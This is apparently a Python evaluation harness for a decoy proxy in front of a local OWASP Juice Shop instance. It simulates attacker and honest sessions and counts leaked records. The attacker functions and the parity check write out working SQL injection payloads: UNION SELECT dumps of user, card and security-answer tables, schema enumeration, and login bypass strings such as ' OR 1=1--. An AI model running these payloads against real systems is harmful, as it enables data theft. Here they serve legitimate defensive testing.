"""
What does an attacker take from a second application? (semester 8, docs/SEM8_PLAN.md)

The same question as tools/containment_eval.py, asked of OWASP Juice Shop, with the
semester 7 meter exactly as it was frozen: it has never seen this application. Leaks are
counted at the attacker's end, and injections in the real application's own access log.

    no_decoy        the semester 7 setup for this application: scored, never diverted
    forward_first   + the generated twin, moved to on the request AFTER the decision
    contain         + the deciding request itself is contained
    adapted         + the login is described to the meter, and names with an apostrophe (adf/proxy/dialect.py)
    baited          + the one bait that fits, certified for this application by
                      tools/certify_twin.py; its bite rates are still the portal's

    python -m tools.twin_eval --sessions 48

The traffic was written before any result was seen, and includes cases the system should
find hard: honest searches with an apostrophe, and attackers who never send a payload.
`curious_walk` was added later, with the bait. It TAKES any field it does not know, so it
shows that the bait works from end to end. It says nothing about how many attackers would.
"""

from __future__ import annotations

import argparse
import json
import os
import random
import re
import sqlite3
import statistics
import tempfile
import time
from pathlib import Path

import httpx

from adf.decoy.twin import private_values, public_text
from tools.stats_report import wilson
from tools.twin_stack import proxy_env, start_proxy, two_copies

_AS_FROZEN = {"ADF_APPLICATION__LOGIN_PATH": "", "ADF_APPLICATION__NAMES_WITH_APOSTROPHE": "false", "ADF_APPLICATION__WITHIN_FITTED": "false"}
_NO_BAIT = {"ADF_BAIT__ENABLED": "false"}
ARMS = {
    "no_decoy": {"ADF_MODE": "b2_passive", **_AS_FROZEN, **_NO_BAIT},
    "forward_first": {"ADF_CONTAINMENT__SCORE_BEFORE_FORWARD": "false",
                      "ADF_CONTAINMENT__WITHHOLD_RESPONSE": "false", **_AS_FROZEN, **_NO_BAIT},
    "contain": {**_AS_FROZEN, **_NO_BAIT},
    "adapted": _NO_BAIT,
    "baited": {},
}
SEARCH = "/rest/products/search"
#: What the search selects in the pinned version. With any other number a UNION only gives an error.
COLUMNS = 10
#: Development sessions, and the ones kept aside for the reported run.
DEV_SEED, FRESH_SEED = 820_000, 1_320_000
#: Demo accounts Juice Shop documents publicly. Attack and honest sessions use different
#: ones, because a signed token for one account in one second is the same token.
ATTACKER = ("jim@juice-sh.op", "ncc-1701", 2)
HONEST = ("bender@juice-sh.op", "OhG0dPlease1nsertLiquor!", 3)


_LAST_LOGIN: dict[str, float] = {}


class Visitor:
    def __init__(self, base: str, facts: dict[str, str], own: set[str]) -> None:
        self.http = httpx.Client(base_url=base, timeout=20, trust_env=False)
        self.pattern = re.compile("|".join(re.escape(f) for f in sorted(facts, key=len, reverse=True)))
        self.own, self.shown = own, []

    def __call__(self, method: str, path: str, **kw) -> httpx.Response:
        r = self.http.request(method, path, **kw)
        self.shown.append({"facts": set(self.pattern.findall(r.text)) - self.own,
                           "ms": r.elapsed.total_seconds() * 1000, "status": r.status_code})
        return r

    def login(self, email: str, password: str) -> bool:
        # One account signing in twice within a second gets the same signed token both
        # times, and the proxy then rightly takes the two for one visitor. Real people do
        # not do that; a fast script does, and it would blur the sessions being counted.
        # A full second between them, not "another second on our clock": the container's
        # clock runs apart from ours, and two sessions were merged that way (2026-12-29).
        account = email if "'" not in email else "injected"
        time.sleep(max(0.0, _LAST_LOGIN.get(account, 0.0) + 1.02 - time.monotonic()))
        r = self("POST", "/rest/user/login", json={"email": email, "password": password})
        if r.status_code != 200:
            return False
        _LAST_LOGIN[account] = time.monotonic()
        token = r.json()["authentication"]["token"]
        self.http.headers["Authorization"] = f"Bearer {token}"
        self.http.cookies.set("token", token)
        return True


# -- attackers ---------------------------------------------------------------

def _union(table: str, columns: str, rng: random.Random) -> str:
    end = rng.choice(["--", "-- ", "/*"])
    cols = (columns.split(",") + [str(i) for i in range(1, COLUMNS + 1)])[:COLUMNS]
    return f"{rng.choice(['zz', 'qwert', ''])}')) UNION SELECT {','.join(cols)} FROM {table}{end}"


def union_dump(v: Visitor, rng: random.Random) -> None:
    v("GET", SEARCH, params={"q": rng.choice(["apple", "juice", "banana"])})
    v("GET", SEARCH, params={"q": "'"})
    v("GET", SEARCH, params={"q": "'))--"})
    for table, cols in rng.sample([("Users", "id,email,password,role"), ("Cards", "id,fullName,cardNum,expYear"),
                                   ("SecurityAnswers", "id,answer,UserId"), ("Addresses", "id,fullName,streetAddress,mobileNum")], 3):
        v("GET", SEARCH, params={"q": _union(table, cols, rng)})


def one_shot(v: Visitor, rng: random.Random) -> None:
    """Knows the application already: the very first request is the dump."""
    v("GET", SEARCH, params={"q": _union("Users", "id,email,password,role", rng)})
    v("GET", SEARCH, params={"q": _union("Cards", "id,fullName,cardNum,expYear", rng)})


def login_bypass(v: Visitor, rng: random.Random) -> None:
    v("GET", SEARCH, params={"q": ""})
    if v.login(rng.choice(["' OR 1=1--", "admin@juice-sh.op'--", "' OR true--"]), "x"):
        for path in ("/api/Users", "/rest/user/authentication-details", "/api/Complaints"):
            v("GET", path)


def basket_walk(v: Visitor, rng: random.Random) -> None:
    """No payload at all: only other people's ids."""
    v.login(*ATTACKER[:2])
    for i in rng.sample(range(1, 6), 5):
        v("GET", f"/rest/basket/{i}")
    v("GET", "/api/Users")


def quiet_reader(v: Visitor, rng: random.Random) -> None:
    """Calls a public endpoint that happens to include password hashes."""
    v("GET", SEARCH, params={"q": rng.choice(["lemon", "juice"])})
    v("GET", "/rest/memories")


def curious_walk(v: Visitor, rng: random.Random) -> None:
    """The basket walk by someone who reads the raw answers and tries what the application's own
    pages never use: a parameter named in a remark, or a field sent back."""
    v.login(*ATTACKER[:2])
    extra: dict[str, str] = {}
    for i in rng.sample(range(1, 6), 5):
        answer = v("GET", f"/rest/basket/{i}", params=extra or None)
        found = answer.json() if "json" in answer.headers.get("content-type", "") else {}
        odd = {k: str(x) for k, x in found.items() if k not in ("status", "data", "error")}
        told = {name: value for x in odd.values() for name, value in re.findall(r"\?(\w+)=(\w+)", x)}
        extra = told or odd or extra            # does what a remark says, else sends the field back
    v("GET", "/api/Users", params=extra or None)


# -- honest visitors ---------------------------------------------------------

def browse(v: Visitor, rng: random.Random) -> None:
    for q in ("", *rng.sample(["apple", "juice", "green smoothie", "t-shirt", "sticker", "owasp"], 3)):
        v("GET", SEARCH, params={"q": q})
    for i in rng.sample(range(1, 20), 3):
        v("GET", f"/rest/products/{i}/reviews")


def shop(v: Visitor, rng: random.Random) -> None:
    v.login(*HONEST[:2])
    v("GET", "/rest/user/whoami")
    v("GET", f"/rest/basket/{HONEST[2]}")
    v("GET", SEARCH, params={"q": rng.choice(["apple", "melon", "banana"])})
    v("GET", "/api/Cards")
    v("GET", "/api/Addresss")


def apostrophe(v: Visitor, rng: random.Random) -> None:
    v("GET", SEARCH, params={"q": rng.choice(["o'saft", "d'or", "kid's juice", "world's best"])})
    v("GET", SEARCH, params={"q": rng.choice(["orange", "best"])})
    v("GET", "/rest/products/1/reviews")


def mistyped(v: Visitor, rng: random.Random) -> None:
    v.login(HONEST[0], "wrong-one")
    v.login(HONEST[0], "wrong-two")
    shop(v, rng)


ATTACKS = {f.__name__: f for f in (union_dump, one_shot, login_bypass, basket_walk, quiet_reader, curious_walk)}
BENIGN = {f.__name__: f for f in (browse, shop, apostrophe, mistyped)}


# -- measuring ---------------------------------------------------------------

def facts_of(folder: Path, plan) -> tuple[dict[str, str], dict[int, set[str]]]:
    conn = sqlite3.connect(folder / "source.sqlite")
    try:
        public = public_text(conn, plan)
        facts = {v: w for v, w in private_values(conn, plan).items() if v not in public}
        # 17 is `demo`, used by tools/own_view_eval.py
        return facts, {uid: values_of(conn, uid) for uid in (ATTACKER[2], HONEST[2], 17)}
    finally:
        conn.close()


def values_of(conn: sqlite3.Connection, uid: int) -> set[str]:
    return {str(v) for t, c in (("Users", "id"), ("Addresses", "UserId"), ("Cards", "UserId"), ("SecurityAnswers", "UserId"))
            for row in conn.execute(f'SELECT * FROM {t} WHERE "{c}" = ?', (uid,)) for v in row}


def injections_seen(copy) -> int:
    """From the real application's own log, not from the proxy under test."""
    return len(re.findall(r"UNION(?:%20|\+)SELECT", copy.access_log(), re.I))


def _shape(value):
    """What a page looks like with its data removed."""
    if isinstance(value, dict):
        return {k: _shape(v) for k, v in sorted(value.items())}
    if isinstance(value, list):
        return [len(value), _shape(value[0]) if value else None]
    return type(value).__name__


def parity(app_port: int) -> dict:
    """The same requests to both copies directly: does anything but the data differ?"""
    who, answers, ms = [], [], ([], [])
    for i in range(2):
        v = httpx.Client(base_url=f"http://127.0.0.1:{app_port + i}", timeout=20, trust_env=False)
        token = v.post("/rest/user/login", json={"email": "' OR 1=1--", "password": "x"}).json()["authentication"]["token"]
        v.headers["Authorization"] = f"Bearer {token}"
        who.append(v)
    rest = ",".join(str(i) for i in range(2, COLUMNS + 1))
    payloads = ["", "apple", "'", "'))--", f"')) ORDER BY {COLUMNS}--", f"')) ORDER BY {COLUMNS + 1}--",
                "')) UNION SELECT 1--", f"zz')) UNION SELECT sql,{rest} FROM sqlite_master--",
                f"zz')) UNION SELECT sqlite_version(),{rest}--",
                *(f"zz')) UNION SELECT id,{rest} FROM {t}--"
                  for t in ("Users", "Cards", "Addresses", "SecurityAnswers", "Feedbacks", "nosuchtable"))]
    paths = [(SEARCH, {"q": q}) for q in payloads] + [(p, None) for p in (
        "/api/Users", "/api/Feedbacks", "/api/Complaints", "/api/Users/1", "/api/Users/99", "/rest/basket/1",
        "/rest/basket/99", "/rest/memories", "/rest/user/whoami", "/rest/user/authentication-details",
        "/rest/products/1/reviews", "/api/Products/1", "/ftp", "/nosuchpage", "/rest/nosuchpage")]
    for path, params in paths:
        pair = []
        for i, v in enumerate(who):
            r = v.get(path, params=params)
            body = _shape(r.json()) if "json" in r.headers.get("content-type", "") else None
            pair.append((r.status_code, r.headers.get("content-type"), sorted(r.headers), body))
            if "UNION SELECT id" in str(params) and "nosuchtable" not in str(params) and r.status_code != 200:
                raise RuntimeError(f"this injection does not work, so it compares nothing: {params}")
            ms[i].extend(v.get(path, params=params).elapsed.total_seconds() * 1000 for _ in range(5))
        answers.append((path, params, pair[0] == pair[1]))
    return {"requests": len(answers), "same_status_headers_and_structure": sum(a[2] for a in answers),
            "different": [a[:2] for a in answers if not a[2]],
            "median_ms_real": round(statistics.median(ms[0]), 2), "median_ms_twin": round(statistics.median(ms[1]), 2)}


def run_arm(arm: str, folder: Path, copies, plan, sessions: int, seed: int, app_port: int, port: int) -> dict:
    facts, own = facts_of(folder, plan)
    rows, before_count = [], injections_seen(copies[0])
    with tempfile.TemporaryDirectory() as logs:
        env = proxy_env(folder, app_port, port, ADF_LOGGING__LOG_DIR=logs, ADF_LOGGING__LABEL_DIR=logs,
                        ADF_BAIT__HOLDOUT_FRACTION="0", **ARMS[arm])
        proxy = start_proxy(env)
        try:
            for stream, kinds in (("attack", ATTACKS), ("benign", BENIGN)):
                for i in range(sessions):
                    kind = list(kinds)[i % len(kinds)]
                    who = Visitor(f"http://127.0.0.1:{port}", facts,
                                  own[ATTACKER[2] if stream == "attack" else HONEST[2]])
                    who("GET", "/rest/admin/application-version")
                    kinds[kind](who, random.Random(f"{seed}:{stream}:{i}"))
                    rows.append({"arm": arm, "stream": stream, "kind": kind, "shown": who.shown,
                                 "sid": who.http.cookies.get("adf_sid")})
                    who.http.close()
        finally:
            proxy.terminate()
            proxy.wait(10)
        actions: dict[str, list[str]] = {}
        baited: dict[str, int] = {}
        bitten: set[str] = set()
        for f in Path(logs).glob("proxy.*.jsonl"):
            for line in f.open(encoding="utf-8"):
                r = json.loads(line)
                actions.setdefault(r["session"]["session_id"], []).append(r["decision"]["action"])
                if r["bait"]["injected"]:
                    baited[r["session"]["session_id"]] = baited.get(r["session"]["session_id"], 0) + 1
                if r["bite"]["occurred"]:
                    bitten.add(r["session"]["session_id"])
    if len({r["sid"] for r in rows}) != len(rows):
        raise RuntimeError("two sessions were taken for one visitor; the counts would be wrong")
    for row in rows:
        row |= {"baits_shown": baited.get(row["sid"], 0), "bit": row["sid"] in bitten}
        decided = next((i for i, a in enumerate(actions.get(row["sid"], [])) if a == "divert"), None)
        shown = row.pop("shown")
        before = set().union(*(s["facts"] for s in shown[:decided]))
        after = set().union(*(s["facts"] for s in shown[decided:])) - before if decided is not None else set()
        row |= {"caught": decided is not None, "requests": len(shown), "before": len(before), "after": len(after),
                "statuses": [s["status"] for s in shown],
                "decision_ms": shown[decided]["ms"] if decided is not None else None}
        del row["sid"]
    if arm == "no_decoy":           # an attack that fails on the undefended site cannot show a defence
        idle = {r["kind"] for r in rows if r["kind"] in ("union_dump", "one_shot", "login_bypass")
                and not r["before"] + r["after"]}
        if idle:
            raise RuntimeError(f"these attacks take nothing from the real application: {sorted(idle)}")
    return {"rows": rows, "injections_on_real_app": injections_seen(copies[0]) - before_count}


def summarise(arm: dict) -> dict:
    att = [r for r in arm["rows"] if r["stream"] == "attack"]
    ben = [r for r in arm["rows"] if r["stream"] == "benign"]
    caught = [r for r in att if r["caught"]]
    leaking = sum(r["after"] > 0 for r in caught)
    kinds = lambda rows: {k: f"{sum(r['caught'] for r in rows if r['kind'] == k)}/{sum(r['kind'] == k for r in rows)}"
                          for k in dict.fromkeys(r["kind"] for r in rows)}
    return {"attack_caught": f"{len(caught)}/{len(att)}", "benign_diverted": f"{sum(r['caught'] for r in ben)}/{len(ben)}",
            "caught_but_leaked": f"{leaking}/{len(caught)}",
            "leak_rate_95": [round(x, 3) for x in wilson(leaking, len(caught))] if caught else None,
            "facts_at_or_after_decision": sum(r["after"] for r in caught),
            "facts_before_decision": sum(r["before"] for r in caught),
            "facts_by_attackers_never_caught": sum(r["before"] for r in att if not r["caught"]),
            "injections_on_real_app": arm["injections_on_real_app"],
            "attacks_caught_by_kind": kinds(att), "benign_diverted_by_kind": kinds(ben),
            "shown_bait_and_bit": {s: f"{sum(r['bit'] for r in rows)}/{sum(r['baits_shown'] > 0 for r in rows)}"
                                   for s, rows in (("attack", att), ("benign", ben))}}


def main() -> None:
    ap = argparse.ArgumentParser(description="Leak evaluation on OWASP Juice Shop.")
    ap.add_argument("--sessions", type=int, default=40, help="per stream and arm")
    ap.add_argument("--seed", type=int, default=DEV_SEED)
    ap.add_argument("--fresh-seeds", action="store_true",
                    help="the seeds kept aside for the reported run; use them once, with the tagged code")
    ap.add_argument("--second", action="store_true", help="with the second detector, and only the arm that is adapted to the application")
    ap.add_argument("--port-base", type=int, default=23000)
    ap.add_argument("--out", default=None, help="default: data/eval/twin_juiceshop[_dev].json")
    args = ap.parse_args()
    if args.fresh_seeds:
        args.seed = FRESH_SEED
    if args.second:
        os.environ["ADF_APPLICATION__METER"] = "second"
    args.out = args.out or f"data/eval/twin_juiceshop{'' if args.fresh_seeds else '_dev'}.json"
    if args.fresh_seeds and Path(args.out).exists():
        raise SystemExit(f"{args.out} exists: the reported run is made once. Move it away if the code has changed.")
    started, result = time.time(), {"sessions_per_stream": args.sessions, "seed": args.seed, "detector": "second" if args.second else "frozen", "arms": {}}
    with tempfile.TemporaryDirectory() as d, two_copies(Path(d), args.port_base, name="adf-twineval") as (copies, plan):
        result["parity"] = parity(args.port_base)
        for i, arm in enumerate(["adapted"] if args.second else ARMS):
            done = run_arm(arm, Path(d), copies, plan, args.sessions, args.seed, args.port_base, args.port_base + 10 + i)
            result["arms"][arm] = {"summary": summarise(done), "sessions": done["rows"]}
    Path(args.out).parent.mkdir(parents=True, exist_ok=True)
    Path(args.out).write_text(json.dumps(result, indent=1), encoding="utf-8")
    for arm, r in result["arms"].items():
        print(f"\n{arm}")
        for k, v in r["summary"].items():
            print(f"  {k:34}{v}")
    print(f"\nreal application against twin, asked directly: {json.dumps(result['parity'])}")
    print(f"\nwrote {args.out} ({time.time() - started:.0f}s)")


if __name__ == "__main__":
    main()
